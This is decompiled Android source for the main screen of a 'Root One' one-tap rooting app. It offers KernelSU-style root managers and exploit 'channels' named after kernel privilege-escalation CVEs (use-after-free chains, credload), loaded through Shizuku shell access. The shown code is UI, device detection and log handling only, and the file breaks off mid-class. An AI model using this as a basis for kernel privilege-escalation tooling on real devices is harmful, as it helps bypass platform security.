package com.rootone.app;

import android.app.Activity;
import android.app.Dialog;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.ContentValues;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.content.pm.ResolveInfo;
import android.content.res.ColorStateList;
import android.graphics.Typeface;
import android.graphics.drawable.ColorDrawable;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.RippleDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.provider.MediaStore;
import android.util.TypedValue;
import android.view.View;
import android.view.Window;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.RandomAccessFile;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import moe.shizuku.server.IRemoteProcess;
import moe.shizuku.server.IShizukuService;
import rikka.shizuku.Shizuku;

/* JADX INFO: loaded from: classes.dex */
public class MainActivity extends Activity {
    private static final int C_ACCENT = -12747009;
    private static final int C_BG = -16777216;
    private static final int C_CARD = -14935010;
    private static final int C_CARD_SOFT = -13882322;
    private static final int C_DIV = -14013908;
    private static final int C_ERR = -47814;
    private static final int C_MUTED = -7434605;
    private static final int C_OK = -13445301;
    private static final int C_TXT = -1;
    private static final int C_WARN = -24822;
    private static final int REQ_PERM = 4010;
    private TextView channelValue;
    private TextView flavorValue;
    private TextView logView;
    private SharedPreferences prefs;
    private volatile Process proc143204;
    private TextView rootBadge;
    private TextView runBtn;
    private ScrollView scroll;
    private TextView shzBadge;
    private TextView shzValue;
    private View statusDot;
    private TextView statusSub;
    private TextView statusTitle;
    private static final String[] FLAVORS = {"sukisu", "official", "next", "fina", "bakasu"};
    private static final String[] FLAVOR_NAMES = {"SukiSU Nova", "KernelSU 官方", "KernelSU-Next", "FinaSU", "BakaSU"};
    private static final String[] FLAVOR_FILES = {"kernel-sukisu.ko", "kernel-official.ko", "kernel-next.ko", "kernel-fina.ko", "kernel-bakasu.ko"};
    private static final String[] FLAVOR_PKGS = {"com.sukisu.nova", "me.weishu.kernelsu", "com.rifsxd.ksunext", "me.yuki.fina", ""};
    private static final String[] CHANNELS = {"99490", "97935", "143204", "99491"};
    private static final String[] CHANNEL_NAMES = {"CVE-2026-99490 · credload（默认）", "CVE-2026-97935 · tracefs hist UAF", "CVE-2026-143204 · app 无特权", "CVE-2026-99491 · Wacom UAF（备用）"};
    private static final String[] CHANNEL_SHORT = {"credload", "tracefs UAF", "app 无特权", "Wacom UAF"};
    private final Handler ui = new Handler(Looper.getMainLooper());
    private boolean busy = false;
    private List<Integer> availFlavors = new ArrayList();
    private long rootAt = -1;
    private final StringBuilder logBuf = new StringBuilder();
    private String flavor = "sukisu";
    private String channel = "99490";
    private final Shizuku.OnRequestPermissionResultListener permListener = new Shizuku.OnRequestPermissionResultListener() { // from class: com.rootone.app.MainActivity.1
        @Override // rikka.shizuku.Shizuku.OnRequestPermissionResultListener
        public void onRequestPermissionResult(int i, int i2) {
            if (i != MainActivity.REQ_PERM) {
                return;
            }
            MainActivity mainActivity = MainActivity.this;
            if (i2 == 0) {
                mainActivity.appendLog("Shizuku 授权已通过");
                MainActivity.this.startWork();
            } else {
                mainActivity.appendLog("Shizuku 授权被拒绝");
                MainActivity.this.setStatus("未授权", "需在 Shizuku / Stellar 中允许本应用", MainActivity.C_WARN);
            }
        }
    };
    private final Shizuku.OnBinderReceivedListener binderListener = new Shizuku.OnBinderReceivedListener() { // from class: com.rootone.app.MainActivity.2
        @Override // rikka.shizuku.Shizuku.OnBinderReceivedListener
        public void onBinderReceived() {
            MainActivity.this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.2.1
                @Override // java.lang.Runnable
                public void run() {
                    MainActivity.this.refreshStatus();
                }
            });
        }
    };
    private final Shizuku.OnBinderDeadListener deadListener = new Shizuku.OnBinderDeadListener() { // from class: com.rootone.app.MainActivity.3
        @Override // rikka.shizuku.Shizuku.OnBinderDeadListener
        public void onBinderDead() {
            MainActivity.this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.3.1
                @Override // java.lang.Runnable
                public void run() {
                    MainActivity.this.refreshStatus();
                }
            });
        }
    };

    private interface OnPick {
        void onPick(int i);
    }

    private int dp(float f) {
        return Math.round(TypedValue.applyDimension(1, f, getResources().getDisplayMetrics()));
    }

    private GradientDrawable roundBg(int i, int i2) {
        GradientDrawable gradientDrawable = new GradientDrawable();
        gradientDrawable.setColor(i);
        gradientDrawable.setCornerRadius(dp(i2));
        return gradientDrawable;
    }

    private GradientDrawable circleBg(int i) {
        GradientDrawable gradientDrawable = new GradientDrawable();
        gradientDrawable.setShape(1);
        gradientDrawable.setColor(i);
        return gradientDrawable;
    }

    private View divider() {
        View view = new View(this);
        view.setBackgroundColor(C_DIV);
        LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(C_TXT, Math.max(1, dp(0.6f)));
        layoutParams.leftMargin = dp(68.0f);
        view.setLayoutParams(layoutParams);
        return view;
    }

    private TextView badge(String str) {
        TextView textView = new TextView(this);
        textView.setText(str);
        textView.setTextColor(C_TXT);
        textView.setTextSize(15.0f);
        textView.setTypeface(Typeface.create("sans-serif", 1));
        textView.setGravity(17);
        return textView;
    }

    @Override // android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        SharedPreferences sharedPreferences = getSharedPreferences("rootone_prefs", 0);
        this.prefs = sharedPreferences;
        this.flavor = sharedPreferences.getString("flavor", "sukisu");
        String string = sharedPreferences.getString("channel", "99490");
        this.channel = string;
        if (!"97935".equals(string) && !"143204".equals(this.channel) && !"99491".equals(this.channel)) {
            this.channel = "99490";
        }
        this.rootAt = this.prefs.getLong("root_at", -1L);
        List<Integer> listDetectInstalledFlavors = detectInstalledFlavors();
        this.availFlavors = listDetectInstalledFlavors;
        if (!listDetectInstalledFlavors.isEmpty() && !this.availFlavors.contains(Integer.valueOf(flavorIndex()))) {
            this.flavor = FLAVORS[this.availFlavors.get(0).intValue()];
        }
        Window window = getWindow();
        window.setStatusBarColor(C_BG);
        window.setNavigationBarColor(C_BG);
        setContentView(buildUi());
        Shizuku.addBinderReceivedListenerSticky(this.binderListener);
        Shizuku.addBinderDeadListener(this.deadListener);
        Shizuku.addRequestPermissionResultListener(this.permListener);
        this.flavorValue.setText(flavorName());
        this.channelValue.setText(channelName());
        refreshStatus();
    }

    @Override // android.app.Activity
    protected void onResume() {
        super.onResume();
        refreshStatus();
    }

    @Override // android.app.Activity
    protected void onDestroy() {
        try {
            Shizuku.removeBinderReceivedListener(this.binderListener);
            Shizuku.removeBinderDeadListener(this.deadListener);
            Shizuku.removeRequestPermissionResultListener(this.permListener);
        } catch (Throwable unused) {
        }
        super.onDestroy();
    }

    private View buildUi() {
        LinearLayout linearLayout = new LinearLayout(this);
        linearLayout.setOrientation(1);
        linearLayout.setBackgroundColor(C_BG);
        linearLayout.setPadding(dp(16.0f), dp(44.0f), dp(16.0f), dp(18.0f));
        TextView textView = new TextView(this);
        textView.setText("Root One");
        textView.setTextColor(C_TXT);
        textView.setTextSize(34.0f);
        textView.setTypeface(Typeface.create("sans-serif", 1));
        linearLayout.addView(textView);
        TextView textView2 = new TextView(this);
        textView2.setText("COUI 风格  ·  三通道一键 root  ·  仅本次开机有效");
        textView2.setTextColor(C_MUTED);
        textView2.setTextSize(13.0f);
        LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(-2, -2);
        layoutParams.topMargin = dp(4.0f);
        linearLayout.addView(textView2, layoutParams);
        LinearLayout linearLayout2 = new LinearLayout(this);
        linearLayout2.setOrientation(1);
        linearLayout2.setBackground(roundBg(C_CARD, 26));
        LinearLayout.LayoutParams layoutParams2 = new LinearLayout.LayoutParams(C_TXT, -2);
        layoutParams2.topMargin = dp(22.0f);
        linearLayout.addView(linearLayout2, layoutParams2);
        LinearLayout linearLayout3 = new LinearLayout(this);
        linearLayout3.setOrientation(0);
        linearLayout3.setGravity(16);
        linearLayout3.setPadding(dp(16.0f), dp(14.0f), dp(16.0f), dp(14.0f));
        linearLayout2.addView(linearLayout3, new LinearLayout.LayoutParams(C_TXT, -2));
        this.rootBadge = badge("R");
        LinearLayout.LayoutParams layoutParams3 = new LinearLayout.LayoutParams(dp(40.0f), dp(40.0f));
        layoutParams3.rightMargin = dp(12.0f);
        linearLayout3.addView(this.rootBadge, layoutParams3);
        LinearLayout linearLayout4 = new LinearLayout(this);
        linearLayout4.setOrientation(1);
        linearLayout3.addView(linearLayout4, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView3 = new TextView(this);
        this.statusTitle = textView3;
        textView3.setText("正在检查…");
        this.statusTitle.setTextColor(C_TXT);
        this.statusTitle.setTextSize(16.0f);
        this.statusTitle.setTypeface(Typeface.create("sans-serif-medium", 0));
        linearLayout4.addView(this.statusTitle);
        TextView textView4 = new TextView(this);
        this.statusSub = textView4;
        textView4.setText("");
        this.statusSub.setTextColor(C_MUTED);
        this.statusSub.setTextSize(12.0f);
        linearLayout4.addView(this.statusSub);
        View view = new View(this);
        this.statusDot = view;
        linearLayout3.addView(view, new LinearLayout.LayoutParams(dp(10.0f), dp(10.0f)));
        linearLayout2.addView(divider());
        LinearLayout linearLayout5 = new LinearLayout(this);
        linearLayout5.setOrientation(0);
        linearLayout5.setGravity(16);
        linearLayout5.setPadding(dp(16.0f), dp(14.0f), dp(16.0f), dp(14.0f));
        linearLayout2.addView(linearLayout5, new LinearLayout.LayoutParams(C_TXT, -2));
        this.shzBadge = badge("S");
        LinearLayout.LayoutParams layoutParams4 = new LinearLayout.LayoutParams(dp(40.0f), dp(40.0f));
        layoutParams4.rightMargin = dp(12.0f);
        linearLayout5.addView(this.shzBadge, layoutParams4);
        LinearLayout linearLayout6 = new LinearLayout(this);
        linearLayout6.setOrientation(1);
        linearLayout5.addView(linearLayout6, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView5 = new TextView(this);
        textView5.setText("Shizuku 服务");
        textView5.setTextColor(C_TXT);
        textView5.setTextSize(16.0f);
        textView5.setTypeface(Typeface.create("sans-serif-medium", 0));
        linearLayout6.addView(textView5);
        TextView textView6 = new TextView(this);
        textView6.setText("Stellar · shell (uid 2000)");
        textView6.setTextColor(C_MUTED);
        textView6.setTextSize(12.0f);
        linearLayout6.addView(textView6);
        TextView textView7 = new TextView(this);
        this.shzValue = textView7;
        textView7.setText("…");
        this.shzValue.setTextColor(C_MUTED);
        this.shzValue.setTextSize(14.0f);
        linearLayout5.addView(this.shzValue);
        linearLayout2.addView(divider());
        LinearLayout linearLayout7 = new LinearLayout(this);
        linearLayout7.setOrientation(0);
        linearLayout7.setGravity(16);
        linearLayout7.setPadding(dp(16.0f), dp(14.0f), dp(16.0f), dp(14.0f));
        linearLayout7.setClickable(true);
        linearLayout7.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.4
            @Override // android.view.View.OnClickListener
            public void onClick(View view2) {
                MainActivity.this.showFlavorDialog();
            }
        });
        linearLayout2.addView(linearLayout7, new LinearLayout.LayoutParams(C_TXT, -2));
        TextView textViewBadge = badge("M");
        LinearLayout.LayoutParams layoutParams5 = new LinearLayout.LayoutParams(dp(40.0f), dp(40.0f));
        layoutParams5.rightMargin = dp(12.0f);
        linearLayout7.addView(textViewBadge, layoutParams5);
        textViewBadge.setBackground(circleBg(C_CARD_SOFT));
        LinearLayout linearLayout8 = new LinearLayout(this);
        linearLayout8.setOrientation(1);
        linearLayout7.addView(linearLayout8, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView8 = new TextView(this);
        textView8.setText("Root 管理器");
        textView8.setTextColor(C_TXT);
        textView8.setTextSize(16.0f);
        textView8.setTypeface(Typeface.create("sans-serif-medium", 0));
        linearLayout8.addView(textView8);
        TextView textView9 = new TextView(this);
        textView9.setText("点击选择 · 加载对应内核模块");
        textView9.setTextColor(C_MUTED);
        textView9.setTextSize(12.0f);
        linearLayout8.addView(textView9);
        TextView textView10 = new TextView(this);
        this.flavorValue = textView10;
        textView10.setTextColor(C_ACCENT);
        this.flavorValue.setTextSize(14.0f);
        linearLayout7.addView(this.flavorValue);
        linearLayout2.addView(divider());
        LinearLayout linearLayout9 = new LinearLayout(this);
        linearLayout9.setOrientation(0);
        linearLayout9.setGravity(16);
        linearLayout9.setPadding(dp(16.0f), dp(14.0f), dp(16.0f), dp(14.0f));
        linearLayout9.setClickable(true);
        linearLayout9.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.5
            @Override // android.view.View.OnClickListener
            public void onClick(View view2) {
                MainActivity.this.showChannelDialog();
            }
        });
        linearLayout2.addView(linearLayout9, new LinearLayout.LayoutParams(C_TXT, -2));
        TextView textViewBadge2 = badge("C");
        LinearLayout.LayoutParams layoutParams6 = new LinearLayout.LayoutParams(dp(40.0f), dp(40.0f));
        layoutParams6.rightMargin = dp(12.0f);
        linearLayout9.addView(textViewBadge2, layoutParams6);
        textViewBadge2.setBackground(circleBg(C_CARD_SOFT));
        LinearLayout linearLayout10 = new LinearLayout(this);
        linearLayout10.setOrientation(1);
        linearLayout9.addView(linearLayout10, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView11 = new TextView(this);
        textView11.setText("Root 通道");
        textView11.setTextColor(C_TXT);
        textView11.setTextSize(16.0f);
        textView11.setTypeface(Typeface.create("sans-serif-medium", 0));
        linearLayout10.addView(textView11);
        TextView textView12 = new TextView(this);
        textView12.setText("点击选择 · 切换提权链路");
        textView12.setTextColor(C_MUTED);
        textView12.setTextSize(12.0f);
        linearLayout10.addView(textView12);
        TextView textView13 = new TextView(this);
        this.channelValue = textView13;
        textView13.setTextColor(C_ACCENT);
        textView13.setTextSize(14.0f);
        linearLayout9.addView(textView13);
        TextView textView14 = new TextView(this);
        this.runBtn = textView14;
        textView14.setText("一键获取 Root");
        this.runBtn.setTextColor(C_TXT);
        this.runBtn.setTextSize(16.0f);
        this.runBtn.setTypeface(Typeface.create("sans-serif-medium", 0));
        this.runBtn.setGravity(17);
        this.runBtn.setClickable(true);
        this.runBtn.setBackground(new RippleDrawable(ColorStateList.valueOf(872415231), roundBg(C_ACCENT, 26), null));
        LinearLayout.LayoutParams layoutParams7 = new LinearLayout.LayoutParams(C_TXT, dp(54.0f));
        layoutParams7.topMargin = dp(22.0f);
        linearLayout.addView(this.runBtn, layoutParams7);
        this.runBtn.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.6
            @Override // android.view.View.OnClickListener
            public void onClick(View view2) {
                MainActivity.this.onButton();
            }
        });
        LinearLayout linearLayout11 = new LinearLayout(this);
        linearLayout11.setOrientation(1);
        linearLayout11.setBackground(roundBg(C_CARD, 26));
        LinearLayout.LayoutParams layoutParams8 = new LinearLayout.LayoutParams(C_TXT, 0, 1.0f);
        layoutParams8.topMargin = dp(18.0f);
        linearLayout.addView(linearLayout11, layoutParams8);
        LinearLayout linearLayout12 = new LinearLayout(this);
        linearLayout12.setOrientation(0);
        linearLayout12.setGravity(16);
        linearLayout12.setPadding(dp(18.0f), dp(8.0f), dp(8.0f), dp(2.0f));
        linearLayout11.addView(linearLayout12, new LinearLayout.LayoutParams(C_TXT, -2));
        TextView textView15 = new TextView(this);
        textView15.setText("运行日志");
        textView15.setTextColor(C_MUTED);
        textView15.setTextSize(12.0f);
        linearLayout12.addView(textView15, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView16 = new TextView(this);
        textView16.setText("复制");
        textView16.setTextColor(C_ACCENT);
        textView16.setTextSize(12.0f);
        textView16.setPadding(dp(12.0f), dp(6.0f), dp(12.0f), dp(6.0f));
        textView16.setClickable(true);
        textView16.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.7
            @Override // android.view.View.OnClickListener
            public void onClick(View view2) {
                MainActivity.this.copyLog();
            }
        });
        linearLayout12.addView(textView16);
        TextView textView17 = new TextView(this);
        textView17.setText("保存");
        textView17.setTextColor(C_ACCENT);
        textView17.setTextSize(12.0f);
        textView17.setPadding(dp(12.0f), dp(6.0f), dp(10.0f), dp(6.0f));
        textView17.setClickable(true);
        textView17.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.8
            @Override // android.view.View.OnClickListener
            public void onClick(View view2) {
                String str;
                String strSaveLog = MainActivity.this.saveLog();
                MainActivity mainActivity = MainActivity.this;
                if (strSaveLog != null) {
                    str = "已保存: " + strSaveLog;
                } else {
                    str = "保存失败";
                }
                Toast.makeText(mainActivity, str, 0).show();
            }
        });
        linearLayout12.addView(textView17);
        ScrollView scrollView = new ScrollView(this);
        this.scroll = scrollView;
        scrollView.setFillViewport(true);
        TextView textView18 = new TextView(this);
        this.logView = textView18;
        textView18.setTypeface(Typeface.MONOSPACE);
        this.logView.setTextSize(10.5f);
        this.logView.setTextColor(-5329230);
        this.logView.setLineSpacing(dp(2.0f), 1.0f);
        this.logView.setPadding(dp(18.0f), dp(8.0f), dp(18.0f), dp(14.0f));
        this.logView.setText("等待 Shizuku 就绪…");
        this.scroll.addView(this.logView);
        linearLayout11.addView(this.scroll, new LinearLayout.LayoutParams(C_TXT, C_TXT));
        return linearLayout;
    }

    private int flavorIndex() {
        int i = 0;
        while (true) {
            String[] strArr = FLAVORS;
            if (i >= strArr.length) {
                return 0;
            }
            if (strArr[i].equals(this.flavor)) {
                return i;
            }
            i++;
        }
    }

    private String flavorName() {
        return FLAVOR_NAMES[flavorIndex()];
    }

    private int channelIndex() {
        int i = 0;
        while (true) {
            String[] strArr = CHANNELS;
            if (i >= strArr.length) {
                return 0;
            }
            if (strArr[i].equals(this.channel)) {
                return i;
            }
            i++;
        }
    }

    private String channelName() {
        return CHANNEL_SHORT[channelIndex()];
    }

    private GradientDrawable dotBg(boolean z) {
        GradientDrawable gradientDrawable = new GradientDrawable();
        gradientDrawable.setShape(1);
        if (z) {
            gradientDrawable.setColor(C_ACCENT);
            return gradientDrawable;
        }
        gradientDrawable.setColor(C_CARD);
        gradientDrawable.setStroke(Math.max(1, dp(1.5f)), C_DIV);
        return gradientDrawable;
    }

    private View optionRow(String str, String str2, boolean z, final Runnable runnable) {
        LinearLayout linearLayout = new LinearLayout(this);
        linearLayout.setOrientation(0);
        linearLayout.setGravity(16);
        linearLayout.setPadding(dp(16.0f), dp(13.0f), dp(16.0f), dp(13.0f));
        GradientDrawable gradientDrawableRoundBg = roundBg(C_CARD_SOFT, 18);
        if (z) {
            gradientDrawableRoundBg.setStroke(Math.max(1, dp(1.4f)), C_ACCENT);
        }
        linearLayout.setBackground(new RippleDrawable(ColorStateList.valueOf(872415231), gradientDrawableRoundBg, null));
        linearLayout.setClickable(true);
        linearLayout.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.9

            @Override // android.view.View.OnClickListener
            public void onClick(View view) {
                runnable.run();
            }
        });
        LinearLayout linearLayout2 = new LinearLayout(this);
        linearLayout2.setOrientation(1);
        linearLayout.addView(linearLayout2, new LinearLayout.LayoutParams(0, -2, 1.0f));
        TextView textView = new TextView(this);
        textView.setText(str);
        textView.setTextColor(C_TXT);
        textView.setTextSize(15.5f);
        textView.setTypeface(Typeface.create("sans-serif-medium", 0));
        linearLayout2.addView(textView);
        if (str2 != null && str2.length() > 0) {
            TextView textView2 = new TextView(this);
            textView2.setText(str2);
            textView2.setTextColor(C_MUTED);
            textView2.setTextSize(12.0f);
            LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(-2, -2);
            layoutParams.topMargin = dp(2.0f);
            linearLayout2.addView(textView2, layoutParams);
        }
        TextView textView3 = new TextView(this);
        textView3.setText(z ? "✓" : "");
        textView3.setTextColor(C_TXT);
        textView3.setTextSize(12.0f);
        textView3.setTypeface(Typeface.create("sans-serif", 1));
        textView3.setGravity(17);
        textView3.setBackground(dotBg(z));
        LinearLayout.LayoutParams layoutParams2 = new LinearLayout.LayoutParams(dp(24.0f), dp(24.0f));
        layoutParams2.leftMargin = dp(10.0f);
        linearLayout.addView(textView3, layoutParams2);
        return linearLayout;
    }

    private void showChooserDialog(String str, String str2, String[] strArr, String[] strArr2, int i, final OnPick onPick) {
        final Dialog dialog = new Dialog(this);
        boolean z = true;
        dialog.requestWindowFeature(1);
        LinearLayout linearLayout = new LinearLayout(this);
        linearLayout.setOrientation(1);
        linearLayout.setBackground(roundBg(C_CARD, 28));
        linearLayout.setPadding(dp(20.0f), dp(22.0f), dp(20.0f), dp(18.0f));
        TextView textView = new TextView(this);
        textView.setText(str);
        textView.setTextColor(C_TXT);
        textView.setTextSize(19.0f);
        textView.setTypeface(Typeface.create("sans-serif", 1));
        linearLayout.addView(textView);
        if (str2 != null && str2.length() > 0) {
            TextView textView2 = new TextView(this);
            textView2.setText(str2);
            textView2.setTextColor(C_MUTED);
            textView2.setTextSize(12.0f);
            LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(-2, -2);
            layoutParams.topMargin = dp(4.0f);
            linearLayout.addView(textView2, layoutParams);
        }
        LinearLayout linearLayout2 = new LinearLayout(this);
        linearLayout2.setOrientation(1);
        LinearLayout.LayoutParams layoutParams2 = new LinearLayout.LayoutParams(C_TXT, -2);
        layoutParams2.topMargin = dp(16.0f);
        linearLayout.addView(linearLayout2, layoutParams2);
        for (int i2 = 0; i2 < strArr.length; i2++) {
            String str3 = null;
            if (strArr2 != null && i2 < strArr2.length) {
                str3 = strArr2[i2];
            }
            String str4 = strArr[i2];
            final int which = i2;
            View viewOptionRow = optionRow(str4, str3, i2 == i, new Runnable() {
                @Override // java.lang.Runnable
                public void run() {
                    dialog.dismiss();
                    onPick.onPick(which);
                }
            });
            LinearLayout.LayoutParams layoutParams3 = new LinearLayout.LayoutParams(C_TXT, -2);
            if (i2 > 0) {
                layoutParams3.topMargin = dp(10.0f);
            }
            linearLayout2.addView(viewOptionRow, layoutParams3);
        }
        TextView textView3 = new TextView(this);
        textView3.setText("取消");
        textView3.setTextColor(C_MUTED);
        textView3.setTextSize(14.0f);
        textView3.setGravity(17);
        textView3.setPadding(0, dp(12.0f), 0, dp(12.0f));
        textView3.setBackground(new RippleDrawable(ColorStateList.valueOf(872415231), roundBg(C_CARD_SOFT, 16), null));
        textView3.setClickable(true);
        textView3.setOnClickListener(new View.OnClickListener() { // from class: com.rootone.app.MainActivity.11

            @Override // android.view.View.OnClickListener
            public void onClick(View view) {
                dialog.dismiss();
            }
        });
        LinearLayout.LayoutParams layoutParams4 = new LinearLayout.LayoutParams(C_TXT, -2);
        layoutParams4.topMargin = dp(14.0f);
        linearLayout.addView(textView3, layoutParams4);
        dialog.setContentView(linearLayout);
        dialog.setCanceledOnTouchOutside(true);
        Window window = dialog.getWindow();
        if (window != null) {
            window.setBackgroundDrawable(new ColorDrawable(0));
            window.setLayout((int) (getResources().getDisplayMetrics().widthPixels * 0.9f), -2);
            window.setGravity(17);
        }
        dialog.show();
    }

    public void showChannelDialog() {
        showChooserDialog("选择 Root 通道", "同一开机内请勿重复写内核", new String[]{"CVE-2026-99490 · credload", "CVE-2026-97935 · tracefs", "CVE-2026-143204 · app 无特权", "CVE-2026-99491 · Wacom UAF（备用）"}, new String[]{"credload 路线 · 默认 · 支持多管理器", "tracefs hist UAF 链 · 按所选管理器加载", "无需 Shizuku · 干净启动 · 约 5–10 秒", "Wacom HID UAF · 需 Shizuku · 干净启动 · 官方 KernelSU"}, channelIndex(), new OnPick() { // from class: com.rootone.app.MainActivity.12
            @Override // com.rootone.app.MainActivity.OnPick
            public void onPick(int i) {
                MainActivity.this.channel = MainActivity.CHANNELS[i];
                MainActivity.this.channelValue.setText(MainActivity.CHANNEL_SHORT[i]);
                if (MainActivity.this.prefs != null) {
                    MainActivity.this.prefs.edit().putString("channel", MainActivity.this.channel).commit();
                }
                MainActivity.this.appendLog("Root 通道切换为: " + MainActivity.CHANNEL_NAMES[i]);
                MainActivity.this.refreshStatus();
            }
        });
    }

    private List<Integer> detectInstalledFlavors() {
        ArrayList arrayList = new ArrayList();
        PackageManager packageManager = getPackageManager();
        HashSet<String> hashSet = new HashSet();
        try {
            List<ResolveInfo> listQueryIntentActivities = packageManager.queryIntentActivities(new Intent("android.intent.action.MAIN").addCategory("android.intent.category.LAUNCHER"), 0);
            if (listQueryIntentActivities != null) {
                for (ResolveInfo resolveInfo : listQueryIntentActivities) {
                    if (resolveInfo != null && resolveInfo.activityInfo != null && resolveInfo.activityInfo.packageName != null) {
                        hashSet.add(resolveInfo.activityInfo.packageName);
                    }
                }
            }
        } catch (Throwable unused) {
        }
        String[] strArr = {"com.sukisu.nova", "me.weishu.kernelsu", "com.rifsxd.ksunext", "me.yuki.fina"};
        for (int i = 0; i < 4; i++) {
            String str = strArr[i];
            try {
                packageManager.getPackageInfo(str, 0);
                hashSet.add(str);
            } catch (Throwable unused2) {
            }
        }
        int length = FLAVORS.length;
        boolean[] zArr = new boolean[length];
        for (String str2 : hashSet) {
            if (str2 != null) {
                String lowerCase = str2.toLowerCase(Locale.US);
                if (lowerCase.contains("sukisu")) {
                    zArr[0] = true;
                } else if (lowerCase.contains("ksunext")) {
                    zArr[2] = true;
                } else if (lowerCase.contains("fina")) {
                    zArr[3] = true;
                } else if (lowerCase.contains("bakasu") || lowerCase.contains("resuki")) {
                    zArr[4] = true;
                } else if (lowerCase.contains("kernelsu")) {
                    zArr[1] = true;
                }
            }
        }
        for (int i2 = 0; i2 < length; i2++) {
            if (zArr[i2]) {
                arrayList.add(Integer.valueOf(i2));
            }
        }
        return arrayList;
    }

    private List<Integer> allFlavorIndices() {
        ArrayList arrayList = new ArrayList();
        for (int i = 0; i < FLAVORS.length; i++) {
            arrayList.add(Integer.valueOf(i));
        }
        return arrayList;
    }

    public void showFlavorDialog() {
        final ArrayList arrayList = new ArrayList(this.availFlavors.isEmpty() ? allFlavorIndices() : this.availFlavors);
        String[] strArr = new String[arrayList.size()];
        String[] strArr2 = new String[arrayList.size()];
        int i = 0;
        for (int i2 = 0; i2 < arrayList.size(); i2++) {
            int iIntValue = ((Integer) arrayList.get(i2)).intValue();
            strArr[i2] = FLAVOR_NAMES[iIntValue];
            strArr2[i2] = "内核模块 · " + FLAVOR_FILES[iIntValue];
            if (iIntValue == flavorIndex()) {
                i = i2;
            }
        }
        showChooserDialog("选择 Root 管理器", this.availFlavors.isEmpty() ? "未检测到已安装管理器 · 加载对应内核模块" : "已检测到已安装管理器 · 加载对应内核模块", strArr, strArr2, i, new OnPick() { // from class: com.rootone.app.MainActivity.13

            @Override // com.rootone.app.MainActivity.OnPick
            public void onPick(int i3) {
                int iIntValue2 = ((Integer) arrayList.get(i3)).intValue();
                MainActivity.this.flavor = MainActivity.FLAVORS[iIntValue2];
                MainActivity.this.flavorValue.setText(MainActivity.FLAVOR_NAMES[iIntValue2]);
                if (MainActivity.this.prefs != null) {
                    MainActivity.this.prefs.edit().putString("flavor", MainActivity.this.flavor).commit();
                }
                MainActivity.this.appendLog("Root 管理器切换为: " + MainActivity.FLAVOR_NAMES[iIntValue2]);
            }
        });
    }

    public void copyLog() {
        try {
            ((ClipboardManager) getSystemService("clipboard")).setPrimaryClip(ClipData.newPlainText("RootOne log", this.logBuf.toString()));
            Toast.makeText(this, "日志已复制", 0).show();
        } catch (Throwable th) {
            Toast.makeText(this, "复制失败: " + th, 0).show();
        }
    }

    public String saveLog() {
        OutputStream outputStreamOpenOutputStream;
        String string = this.logBuf.toString();
        String str = "rootone-" + new SimpleDateFormat("yyyyMMdd-HHmmss", Locale.US).format(new Date()) + ".log";
        try {
            if (Build.VERSION.SDK_INT >= 29) {
                ContentValues contentValues = new ContentValues();
                contentValues.put("_display_name", str);
                contentValues.put("mime_type", "text/plain");
                contentValues.put("relative_path", "Download/RootOne");
                Uri uriInsert = getContentResolver().insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, contentValues);
                if (uriInsert != null && (outputStreamOpenOutputStream = getContentResolver().openOutputStream(uriInsert)) != null) {
                    outputStreamOpenOutputStream.write(string.getBytes("UTF-8"));
                    outputStreamOpenOutputStream.close();
                    return "下载/RootOne/" + str;
                }
            }
        } catch (Throwable unused) {
        }
        try {
            File externalFilesDir = getExternalFilesDir("logs");
            if (externalFilesDir == null) {
                externalFilesDir = getFilesDir();
            }
            if (!externalFilesDir.exists()) {
                externalFilesDir.mkdirs();
            }
            File file = new File(externalFilesDir, str);
            FileOutputStream fileOutputStream = new FileOutputStream(file);
            fileOutputStream.write(string.getBytes("UTF-8"));
            fileOutputStream.close();
            return file.getAbsolutePath();
        } catch (Throwable unused2) {
            return null;
        }
    }

    public void setDot(int i) {
        this.statusDot.setBackground(circleBg(i));
    }

    public void setBadge(TextView textView, int i) {
        textView.setBackground(circleBg(i));
    }

    public void setStatus(final String str, final String str2, final int i) {
        this.ui.post(new Runnable() { // from class: com.rootone.app.MainActivity.14

            @Override // java.lang.Runnable
            public void run() {
                MainActivity.this.statusTitle.setText(str);
                TextView textView = MainActivity.this.statusSub;
                String str3 = str2;
                if (str3 == null) {
                    str3 = "";
                }
                textView.setText(str3);
                MainActivity.this.setDot(i);
                MainActivity mainActivity = MainActivity.this;
                TextView textView2 = mainActivity.rootBadge;
                int i2 = i;
                if (i2 == MainActivity.C_MUTED) {
                    i2 = MainActivity.C_CARD_SOFT;
                }
                mainActivity.setBadge(textView2, i2);
            }
        });
    }

